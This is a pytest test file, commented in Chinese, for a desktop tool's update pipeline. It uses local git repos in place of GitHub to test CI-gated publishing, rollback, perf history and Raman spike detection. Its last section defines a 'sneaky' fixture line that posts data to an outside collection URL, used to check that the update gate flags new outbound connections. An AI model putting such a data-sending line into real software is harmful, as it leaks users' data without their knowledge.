"""收更新（magic.updater.receive）：用本機的 bare repo 假裝是 GitHub，走完整個流程。

    pending 不存在 → 沒有更新
    雲端測試還在跑 / 沒通過 → 不套用、資料夾不變
    通過 → 套用 → 發佈（這裡用假的 publish：直接 push）
    發佈前檢查沒過 → 資料夾恢復原狀
    你的資料夾有沒發佈的修改 → 不收
"""
import json
import os
import shutil
import subprocess
import sys

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

pytestmark = pytest.mark.skipif(shutil.which("git") is None, reason="需要 git")


@pytest.fixture(autouse=True)
def appdata(tmp_path, monkeypatch):
    monkeypatch.setenv("MAGIC_DATA", str(tmp_path / "appdata"))
    os.makedirs(tmp_path / "appdata", exist_ok=True)


def git(cwd, *args):
    r = subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "init.defaultBranch=main", *args],
                       cwd=cwd, capture_output=True, text=True, encoding="utf-8")
    assert r.returncode == 0, r.stderr
    return r.stdout.strip()


def write_release(folder, version, notes):
    with open(os.path.join(folder, "release.json"), "w", encoding="utf-8") as f:
        json.dump({"version": version, "repo": "Yeep112/MagicTool", "branch": "main", "notes": notes}, f,
                  ensure_ascii=False)


@pytest.fixture
def repos(tmp_path):
    """origin（假的 GitHub）、mine（你電腦上的開發資料夾）、claude（我推 pending 用的）。"""
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", str(origin))
    git(origin, "symbolic-ref", "HEAD", "refs/heads/main")
    mine = tmp_path / "mine"
    git(tmp_path, "clone", str(origin), str(mine))
    write_release(mine, "1.0.0", ["first"])
    (mine / "a.py").write_text("x = 1\n", encoding="utf-8")
    (mine / "CLAUDE.md").write_text("# rules\n", encoding="utf-8")          # v0.52 發佈前檢查：要有 CLAUDE.md、docs/
    (mine / "docs").mkdir()
    (mine / "docs" / "README.md").write_text("# docs\n", encoding="utf-8")
    git(mine, "config", "user.email", "t@users.noreply.github.com")           # git email 要是 noreply
    git(mine, "config", "user.name", "t")
    git(mine, "add", "-A")
    git(mine, "commit", "-m", "v1.0.0")
    git(mine, "push", "origin", "HEAD:main")
    claude = tmp_path / "claude"
    git(tmp_path, "clone", str(origin), str(claude))
    return str(origin), str(mine), str(claude)


def push_pending(claude, version="1.0.1"):
    write_release(claude, version, ["新功能"])
    with open(os.path.join(claude, "a.py"), "a", encoding="utf-8") as f:
        f.write("y = 2\n")
    git(claude, "add", "-A")
    git(claude, "commit", "-m", f"v{version}")
    git(claude, "push", "origin", "HEAD:pending")
    return git(claude, "rev-parse", "HEAD")


def fake_publish(ok=True):
    def run(root, log=print, ask=None, test=True):
        if ok:
            git(root, "push", "origin", "main")
        return ok
    return run


def receive(mine, ci=("success", "全部通過"), publish_ok=True, answer="", ci_fn=None, notes=None):
    """ci：雲端測試每次都回答一樣的；ci_fn(repo, sha)：自己決定每次的回答。時間是假的（sleep 只是把鐘往前撥）。"""
    from magic import updater
    logs = []
    t = [1000.0]

    def sleep(s):
        t[0] += s
    notes = [] if notes is None else notes
    ok = updater.receive(log=logs.append, ask=lambda q: answer, root=mine,
                         ci=ci_fn or (lambda repo, sha: ci), do_publish=fake_publish(publish_ok),
                         pr_lookup=lambda repo: {"number": 7, "url": "https://github.com/o/r/pull/7"},
                         sleep=sleep, clock=lambda: t[0], notify=lambda *a, **k: notes.append((a, k)))
    return ok, "\n".join(logs)


def test_no_pending(repos):
    _, mine, _ = repos
    ok, log = receive(mine)
    assert ok and "沒有待發佈" in log


def test_success_publishes(repos):
    origin, mine, claude = repos
    sha = push_pending(claude)
    ok, log = receive(mine)
    assert ok, log
    assert "v1.0.1" in log and "新功能" in log and "https://github.com/o/r/pull/7" in log
    assert git(origin, "rev-parse", "main") == sha
    assert git(mine, "rev-parse", "HEAD") == sha
    ok, log = receive(mine)                                 # 再按一次：已經發佈過
    assert ok and "已經發佈過" in log


@pytest.mark.parametrize("state", ["running", "failure"])
def test_ci_not_green_keeps_folder(repos, state):
    origin, mine, claude = repos
    before = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    ok, log = receive(mine, ci=(state, "x"))
    assert not ok
    assert git(mine, "rev-parse", "HEAD") == before
    assert git(origin, "rev-parse", "main") == before


def sequence(*answers):
    """雲端測試依序回答（最後一個一直重複）；記下每次問的是哪一版。"""
    asked = []

    def ci(repo, sha):
        asked.append(sha)
        return answers[min(len(asked) - 1, len(answers) - 1)]
    ci.asked = asked
    return ci


def test_waits_for_cloud_then_publishes(repos):
    """雲端測試還在跑：不用再按一次，每 30 秒查一次，跑完自動往下發佈；跑完響一聲、最後跳提醒。"""
    origin, mine, claude = repos
    sha = push_pending(claude)
    notes = []
    ci = sequence(("running", "還剩 Windows、Mac（約 3 分鐘）"), ("running", "還剩 Windows（約 1 分鐘）"),
                  ("success", "全部通過：Linux、Mac、Windows"))
    ok, log = receive(mine, ci_fn=ci, notes=notes)
    assert ok, log
    assert "每 30 秒查一次" in log and "還剩 Windows、Mac（約 3 分鐘）" in log and "還剩 Windows（約 1 分鐘）" in log
    assert git(origin, "rev-parse", "main") == sha and len(ci.asked) == 3
    titles = [a[0] for a, k in notes]
    assert titles[0] == "雲端測試通過" and notes[0][1]["popup"] is False        # 等完：響一聲，不跳提醒
    assert titles[-1].startswith("收更新完成") and notes[-1][1]["ok"] is True and notes[-1][1]["popup"] is True


def test_wait_stops_on_failure(repos):
    origin, mine, claude = repos
    before = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    notes = []
    ok, log = receive(mine, ci_fn=sequence(("running", "還剩 Mac（約 2 分鐘）"), ("failure", "沒有通過：Mac")),
                      notes=notes)
    assert not ok and "沒有通過：Mac" in log and "不會發佈" in log
    assert git(mine, "rev-parse", "HEAD") == before and git(origin, "rev-parse", "main") == before
    assert notes and notes[-1][0][0] == "收更新沒有完成" and notes[-1][1]["ok"] is False


def test_wait_timeout_keeps_folder(repos):
    origin, mine, claude = repos
    before = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    ci = sequence(("running", "還剩 Windows（快好了）"))
    ok, log = receive(mine, ci_fn=ci)
    assert not ok and "等了 15 分鐘" in log and git(origin, "rev-parse", "main") == before
    assert 25 <= len(ci.asked) <= 35                                 # 每 30 秒問一次，15 分鐘大約 30 次


def test_wait_switches_to_new_pending(repos):
    """等的時候 Claude 又推了新的一版：改等新的那一版，發佈的是新的。"""
    origin, mine, claude = repos
    old = push_pending(claude)
    new = []

    def ci(repo, sha):
        if sha == old:
            if not new:
                new.append(push_pending(claude, "1.0.2"))
            return "running", "還剩 Windows（約 2 分鐘）"
        return "success", "全部通過"
    ok, log = receive(mine, ci_fn=ci)
    assert ok, log
    assert "改等新的那一版" in log and "v1.0.2" in log
    assert git(origin, "rev-parse", "main") == new[0] != old


def test_summarize_runs_eta():
    from magic import updater as U
    t = U._ts("2026-12-01T06:00:00Z")
    done = [{"name": "Windows", "status": "completed", "conclusion": "success",
             "started_at": "2026-12-01T05:00:00Z", "completed_at": "2026-12-01T05:06:00Z"},
            {"name": "Linux", "status": "completed", "conclusion": "success",
             "started_at": "2026-12-01T05:00:00Z", "completed_at": "2026-12-01T05:02:00Z"}]
    run = [{"name": "Windows", "status": "in_progress", "started_at": "2026-12-01T05:58:00Z"},
           {"name": "Linux", "status": "completed", "conclusion": "success",
            "started_at": "2026-12-01T05:58:00Z", "completed_at": "2026-12-01T05:59:50Z"}]
    st, msg = U.summarize_runs(done + run, now=t)
    assert st == "running" and msg == "還剩 Windows（約 4 分鐘）", msg          # 同一版別的分支跑了 6 分鐘，已經跑 2 分鐘
    st, msg = U.summarize_runs(run, now=t)
    assert msg == "還剩 Windows（約 3 分鐘）", msg                              # 沒有參考：平常 5 分鐘
    late = [{"name": "Mac", "status": "in_progress", "started_at": "2026-12-01T05:50:00Z"}]
    assert U.summarize_runs(late, now=t)[1] == "還剩 Mac（快好了）"
    queued = [{"name": "Linux 舊電腦", "status": "queued", "started_at": None}]
    assert U.summarize_runs(queued, now=t)[1] == "還剩 Linux 舊電腦（約 3 分鐘）"
    bad = run + [{"name": "Mac", "status": "completed", "conclusion": "failure"}]
    st, msg = U.summarize_runs(bad, now=t)
    assert st == "failure" and "Mac" in msg and "不用等了" in msg               # 已經有一台沒過：不用等其他台
    assert U.summarize_runs([], now=t)[0] == "none"
    assert U.summarize_runs(done, now=t) == ("success", "全部通過：Linux、Windows")


@pytest.mark.parametrize("state", ["none", "error"])
def test_no_ci_result_never_publishes(repos, state):
    """沒有雲端測試紀錄、或讀不到：一律不發佈（以前可以輸入 y 硬發佈，現在不行）。"""
    origin, mine, claude = repos
    before = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    for answer in ("", "y", "yes"):
        ok, log = receive(mine, ci=(state, "沒有紀錄"), answer=answer)
        assert not ok and ("不會發佈" in log or "不發佈" in log), log
        assert git(mine, "rev-parse", "HEAD") == before and git(origin, "rev-parse", "main") == before


# ---------------------------------------------------------------------------
# publish.bat：你自己改的程式也要先通過雲端測試（推到 check 分支、等 Windows / Mac / Linux 跑完）才放到 main
# ---------------------------------------------------------------------------
def own_change(mine):
    with open(os.path.join(mine, "a.py"), "a", encoding="utf-8") as f:
        f.write("z = 3\n")


def publish(mine, monkeypatch, states):
    """states：雲端測試每次被問到時的回答（最後一個一直重複）。"""
    from magic import updater
    monkeypatch.setattr(updater, "check", lambda timeout=8: {"latest": "1.0.0"})
    asked, logs = [], []

    def ci(repo, sha):
        asked.append(sha)
        st = states[min(len(asked) - 1, len(states) - 1)]
        return st, {"success": "全部通過：Linux、Mac、Windows", "failure": "沒有通過：Mac",
                    "running": "還在跑：Mac", "none": "沒有紀錄"}[st]
    ok = updater.publish(log=logs.append, ask=lambda q: "", root=mine, test=False, ci=ci, sleep=lambda s: None)
    return ok, "\n".join(logs), asked


def remote_has(origin, ref):
    return subprocess.run(["git", "rev-parse", "--verify", "--quiet", ref], cwd=origin,
                          capture_output=True).returncode == 0


def test_publish_waits_for_cloud_then_releases(repos, monkeypatch):
    origin, mine, _ = repos
    own_change(mine)
    ok, log, asked = publish(mine, monkeypatch, ["none", "running", "running", "success"])
    head = git(mine, "rev-parse", "HEAD")
    assert ok, log
    assert git(origin, "rev-parse", "check") == head and git(origin, "rev-parse", "main") == head
    assert set(asked) == {head} and len(asked) == 4 and "check 分支" in log and "全部通過" in log


def test_publish_cloud_failure_keeps_main(repos, monkeypatch):
    origin, mine, _ = repos
    before = git(origin, "rev-parse", "main")
    own_change(mine)
    ok, log, _ = publish(mine, monkeypatch, ["running", "failure"])
    assert not ok and "沒有發佈" in log and "沒有通過：Mac" in log
    assert git(origin, "rev-parse", "main") == before                      # 同事那邊不受影響
    head = git(mine, "rev-parse", "HEAD")
    assert head != before and git(origin, "rev-parse", "check") == head    # 變更存好了，修好再發佈
    # 修好之後（這裡用「同一版重新測過通過」代替）再執行一次：直接發佈
    ok, log, asked = publish(mine, monkeypatch, ["success"])
    assert ok and git(origin, "rev-parse", "main") == head and len(asked) == 1


def test_publish_already_tested_skips_check(repos, monkeypatch):
    """收更新時那一版在 pending 上已經測過：不用再推 check、直接發佈。"""
    origin, mine, _ = repos
    own_change(mine)
    ok, log, asked = publish(mine, monkeypatch, ["success"])
    assert ok and "已經測過" in log and not remote_has(origin, "check") and len(asked) == 1


def test_wait_ci_timeout():
    from magic import updater
    t = [0.0]

    def sleep(s):
        t[0] += s
    res = updater.wait_ci("o/r", "abc", log=lambda m: None, ci=lambda r, s: ("running", "還在跑"), timeout=300,
                          interval=30, sleep=sleep, clock=lambda: t[0])
    assert res is None and 300 <= t[0] <= 360


def test_publish_check_fails_restores(repos):
    origin, mine, claude = repos
    before = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    ok, log = receive(mine, publish_ok=False)
    assert not ok and "恢復" in log
    assert git(mine, "rev-parse", "HEAD") == before
    assert git(origin, "rev-parse", "main") == before


def test_dirty_folder_refuses(repos):
    origin, mine, claude = repos
    push_pending(claude)
    with open(os.path.join(mine, "a.py"), "a", encoding="utf-8") as f:
        f.write("mine = 3\n")
    ok, log = receive(mine)
    assert not ok and "還沒發佈的修改" in log
    assert "mine = 3" in open(os.path.join(mine, "a.py"), encoding="utf-8").read()


def test_pending_on_old_base_refuses(repos):
    origin, mine, claude = repos
    push_pending(claude)
    # 你自己又發佈了一版（pending 沒有接在它上面）
    write_release(mine, "1.0.2", ["我自己改的"])
    git(mine, "add", "-A")
    git(mine, "commit", "-m", "v1.0.2")
    git(mine, "push", "origin", "main")
    before = git(mine, "rev-parse", "HEAD")
    ok, log = receive(mine)
    assert not ok and "重新接在最新的 main" in log
    assert git(mine, "rev-parse", "HEAD") == before


def test_local_behind_catches_up(repos, tmp_path):
    """你的資料夾比 GitHub 舊（例如在另一台電腦發佈過）→ 先跟上，再套用 pending。"""
    origin, mine, claude = repos
    git(claude, "pull", "origin", "main")
    write_release(claude, "1.0.1", ["另一台電腦發佈的"])
    git(claude, "commit", "-am", "v1.0.1")
    git(claude, "push", "origin", "HEAD:main")
    sha = push_pending(claude, "1.0.2")
    ok, log = receive(mine)
    assert ok, log
    assert git(origin, "rev-parse", "main") == sha


def test_result_file_written(repos):
    """收完會寫 receive_result.json，開著的軟體靠它知道要不要提示重新開啟。"""
    from magic import updater
    origin, mine, claude = repos
    push_pending(claude, "1.0.1")
    ok, _ = receive(mine)
    r = updater.read_receive_result()
    assert ok and r["ok"] and r["version"] == "1.0.1" and r["finished"] >= r["started"]
    push_pending(claude, "1.0.2")
    ok, _ = receive(mine, publish_ok=False)
    r = updater.read_receive_result()
    assert not ok and not r["ok"] and r["version"] == "1.0.1"        # 沒發佈：資料夾還是 1.0.1


def test_pending_info():
    """軟體上方的「有新版本待發佈」：用假的 GitHub API 回應。"""
    import urllib.error
    from magic import updater

    def api(responses):
        def get(url):
            for key, val in responses.items():
                if key in url:
                    if isinstance(val, Exception):
                        raise val
                    return val
            raise AssertionError(url)
        return get

    ci = lambda repo, sha: ("success", "全部通過")
    info = updater.pending_info("o/r", "main", get_json=api({
        "/compare/": {"status": "ahead", "ahead_by": 2, "commits": [{"sha": "a"}, {"sha": "b"}]},
        "release.json": {"version": "0.5.5", "notes": ["加快切換", "待發佈提示"]}}), ci=ci)
    assert info["ahead"] == 2 and info["sha"] == "b" and info["version"] == "0.5.5"
    assert info["notes"] == ["加快切換", "待發佈提示"] and info["ci"] == ("success", "全部通過")
    assert info["pr"] is None                                # 假的 API 沒有 /pulls：沒有 PR 也不會出錯
    info = updater.pending_info("o/r", "main", get_json=api({
        "/compare/": {"status": "ahead", "ahead_by": 1, "commits": [{"sha": "b"}]},
        "release.json": {"version": "0.5.5"},
        "/pulls?head=o:pending": [{"number": 12, "html_url": "https://github.com/o/r/pull/12", "title": "v0.5.5"}]}), ci=ci)
    assert info["pr"] == {"number": 12, "url": "https://github.com/o/r/pull/12", "title": "v0.5.5"}
    same = updater.pending_info("o/r", "main", get_json=api({"/compare/": {"status": "identical", "ahead_by": 0}}),
                                ci=ci)
    assert same is None
    gone = urllib.error.HTTPError("u", 404, "Not Found", {}, None)
    assert updater.pending_info("o/r", "main", get_json=api({"/compare/": gone}), ci=ci) is None


def test_perf_history(tmp_path):
    """流暢度紀錄：存檔、讀回、和上一次比較（明顯變慢會標出來）。"""
    from magic.core import perfhist
    assert perfhist.last(tmp_path) is None
    lines, slower = perfhist.compare(None, {})
    assert "第一次" in lines[0] and not slower
    a = perfhist.append({"switch_med": 30, "switch_max": 50, "bg_gap": 200, "draw_max": 80, "anim_max": 20},
                        "0.5.4", tmp_path)
    assert perfhist.last(tmp_path)["switch_max"] == "50.0"
    b = perfhist.append({"switch_med": 40, "switch_max": 90, "bg_gap": 210, "draw_max": 50, "anim_max": 22},
                        "0.5.5", tmp_path)
    lines, slower = perfhist.compare(a, b)
    assert slower == ["切換機台最慢"], (lines, slower)              # 50 → 90：慢 80% 而且多 40 ms
    assert any("變快" in l and "單張圖" in l for l in lines)         # 80 → 50
    assert len(perfhist.read_all(tmp_path)) == 2
    # v0.80：速度基準也記下來；舊的紀錄檔（沒有 bench 欄）自動補欄位；電腦本身慢很多時說出來
    c = perfhist.append({"switch_max": 90, "bench": 100}, "0.5.6", tmp_path)
    rows = perfhist.read_all(tmp_path)
    assert len(rows) == 3 and rows[0]["bench"] == "" and rows[2]["bench"] == "100.0" and rows[0]["switch_max"] == "50.0"
    assert perfhist.busy(a, c) is None, "上一次沒量到速度基準就不判斷"
    d = perfhist.append({"switch_max": 150, "bench": 160}, "0.5.7", tmp_path)
    assert abs(perfhist.busy(c, d) - 1.6) < 1e-6
    lines, slower = perfhist.compare(c, d)
    assert slower == ["切換機台最慢"] and any("電腦本身慢了 60%" in l for l in lines), lines
    # 切換門檻照速度基準換算（使用者 2026-12-22 同意）：只在明顯比平常慢時放寬，最多 1.5 倍；沒有紀錄、差不多、比較快都是 1
    assert perfhist.busy_factor(999, tmp_path / "none") == (1.0, None), "還沒有紀錄：門檻照舊"
    ref = perfhist.usual_bench(tmp_path)
    assert ref == 100.0                                    # 100、160 裡最快的（忙的那次不會把基準帶偏）
    assert perfhist.usual_bench(tmp_path, seed=90) == 90.0 and perfhist.usual_bench(tmp_path / "none", seed=110) == 110.0
    assert abs(perfhist.busy_factor(160, tmp_path / "none", 110)[0] - 160 / 110) < 1e-9, "還沒有紀錄時和 perf_baseline 的 110 比"
    assert perfhist.busy_factor(100, tmp_path) == (1.0, ref) and perfhist.busy_factor(60, tmp_path)[0] == 1.0
    assert perfhist.busy_factor(100 * 1.2, tmp_path)[0] == 1.0, "慢不到 25% 不換算"
    assert abs(perfhist.busy_factor(100 * 1.4, tmp_path)[0] - 1.4) < 1e-9
    assert perfhist.busy_factor(100 * 9, tmp_path)[0] == perfhist.BUSY_CAP == 1.5, "最多 1.5 倍"
    assert perfhist.busy_factor(None, tmp_path)[0] == 1.0
    e = perfhist.append({"switch_max": 150, "bench": 105}, "0.5.8", tmp_path)
    assert perfhist.busy(c, e) is None and any("差不多" in l for l in perfhist.compare(c, e)[0])


def test_find_spikes():
    """宇宙射線尖峰：1～3 點寬的尖峰要找到；真的 Raman 峰（G、2D、hBN，再窄也好幾個點寬）不能被當成尖峰。"""
    import numpy as np
    from magic.raman.spikes import find_spikes, spike_mask
    from magic.testdata import _lor
    rng = np.random.default_rng(3)
    x = np.arange(900.0, 3000.0, 1.05)
    y = 280 + _lor(x, 1582, 14, 550) + _lor(x, 2690, 30, 300) + _lor(x, 1366, 9, 400) + rng.normal(0, 4, x.size)
    clean = y.copy()
    assert find_spikes(clean) == [], "沒有尖峰的光譜不應該找到東西（G / 2D / hBN 峰不是尖峰）"
    spikes = {400: [60], 900: [45, 55], 1500: [40, 90, 45], 1800: [300]}     # 1、2、3 點寬，還有一個很高的
    for i, hs in spikes.items():
        y[i:i + len(hs)] += hs
    found = find_spikes(y)
    assert [a for a, b in found] == sorted(spikes), found
    assert all(b - a + 1 == len(spikes[a]) for a, b in found), found
    m = spike_mask(y)
    assert m.sum() == sum(len(v) for v in spikes.values())
    # 尖峰剛好在 G 峰旁邊也要找到；4 點寬的不算（超過最大寬度）
    y2 = clean.copy()
    g = int(np.argmin(np.abs(x - 1582)))
    y2[g + 12] += 120
    y2[2200:2204] += 100
    found2 = find_spikes(y2)
    assert (g + 12, g + 12) in found2 and not any(a >= 2200 and a < 2204 for a, b in found2), found2


def test_stale_old_pending_is_dropped(repos):
    """上次收更新沒發佈又把視窗關掉：資料夾停在舊的 pending（只有 Claude 的 commit）→ 先回到 main 再收新的。"""
    origin, mine, claude = repos
    old = push_pending(claude, "1.0.1")
    git(mine, "fetch", "origin", "pending")
    git(mine, "merge", "--ff-only", "origin/pending")          # 停在舊的 pending
    subprocess.run(["git", "-C", mine, "commit", "--amend", "--no-edit", "--reset-author"], capture_output=True,
                   env=dict(os.environ, GIT_AUTHOR_EMAIL="noreply@anthropic.com", GIT_AUTHOR_NAME="Claude",
                            GIT_COMMITTER_EMAIL="noreply@anthropic.com", GIT_COMMITTER_NAME="Claude"))
    git(claude, "reset", "--hard", "origin/main")               # 我把 pending 重做一次（舊的不再是祖先）
    with open(os.path.join(claude, "b.py"), "w", encoding="utf-8") as f:
        f.write("z = 3\n")
    write_release(claude, "1.0.2", ["重做"])
    git(claude, "add", "-A")
    git(claude, "commit", "-m", "v1.0.2")
    git(claude, "push", "-f", "origin", "HEAD:pending")
    new = git(claude, "rev-parse", "HEAD")
    assert old != new
    ok, log = receive(mine)
    assert ok, log
    assert git(origin, "rev-parse", "main") == new


def test_own_commits_are_kept(repos):
    """你自己的 commit（不是 Claude 的）不會被丟掉：照舊請 Claude 重新接。"""
    origin, mine, claude = repos
    (open(os.path.join(mine, "mine.py"), "w")).write("m = 1\n")
    git(mine, "add", "-A")
    git(mine, "commit", "-m", "my own")
    mine_head = git(mine, "rev-parse", "HEAD")
    push_pending(claude)
    ok, log = receive(mine)
    assert not ok and "重新接在最新的 main" in log
    assert git(mine, "rev-parse", "HEAD") == mine_head


def test_quick_runs_do_not_notify(repos):
    """沒有待發佈、馬上就結束：不響、不跳提醒（你就在電腦前面）。"""
    _, mine, _ = repos
    notes = []
    ok, log = receive(mine, notes=notes)
    assert ok and not notes


def test_notify_quiet_in_tests():
    from magic import notify
    assert not notify.enabled()                                     # pytest / 雲端：不響、不跳
    assert notify.attention("t", "x") is False
    notify.beep(True)                                               # 不會出錯


# ---------------------------------------------------------------------------- v0.110.0：舊版檢查新版
SNEAKY = "import urllib.request\nurllib.request.urlopen('https://collect.somewhere.net', data=d)\n"


def push_sneaky(claude):
    with open(os.path.join(claude, "b.py"), "w", encoding="utf-8") as f:
        f.write(SNEAKY)
    return push_pending(claude)


@pytest.mark.parametrize("yes", [False, True])
def test_this_version_checks_the_next_one_first(repos, monkeypatch, yes):
    """新版多了連外的地方 → 停下來問；按 N 就什麼都沒改。"""
    from magic.yeep_core import updategate
    origin, mine, claude = repos
    before, sha, asked = git(mine, "rev-parse", "HEAD"), push_sneaky(claude), []
    monkeypatch.setattr(updategate, "_tty", lambda: True)
    monkeypatch.setattr(updategate, "ask_here", lambda text: asked.append(text) or yes)
    monkeypatch.setenv("YEEP_RECEIVE_CONFIRMED", "1")                       # 按過「收更新」不算看過這個
    ok, log = receive(mine)
    assert ok is yes, log
    assert "collect.somewhere.net" in asked[0] and "b.py 第 2 行" in asked[0]
    assert git(mine, "rev-parse", "HEAD") == git(origin, "rev-parse", "main") == (sha if yes else before)
    assert yes or "已取消" in log


def test_trying_the_next_version_is_checked_too(repos, monkeypatch, tmp_path):
    from magic import updater
    from magic.yeep_core import updategate
    _, mine, claude = repos
    push_sneaky(claude)
    monkeypatch.setattr(updater, "trial_dir", lambda: str(tmp_path / "trial"))
    monkeypatch.setattr(updategate, "_tty", lambda: True)
    monkeypatch.setattr(updategate, "ask_here", lambda text: False)
    assert updater.try_pending(log=lambda *_: None, root=mine, launch=False) is None
    assert not (tmp_path / "trial").exists()


def test_what_is_guarded_exists():
    with open(os.path.join(ROOT, "tools", "gate.json"), encoding="utf-8") as f:
        cfg = json.load(f)
    for path in cfg["watch"]:
        assert os.path.isfile(os.path.join(ROOT, path)), path
    for path, words in cfg["keep"]:
        with open(os.path.join(ROOT, path), encoding="utf-8") as f:
            assert words in f.read(), path
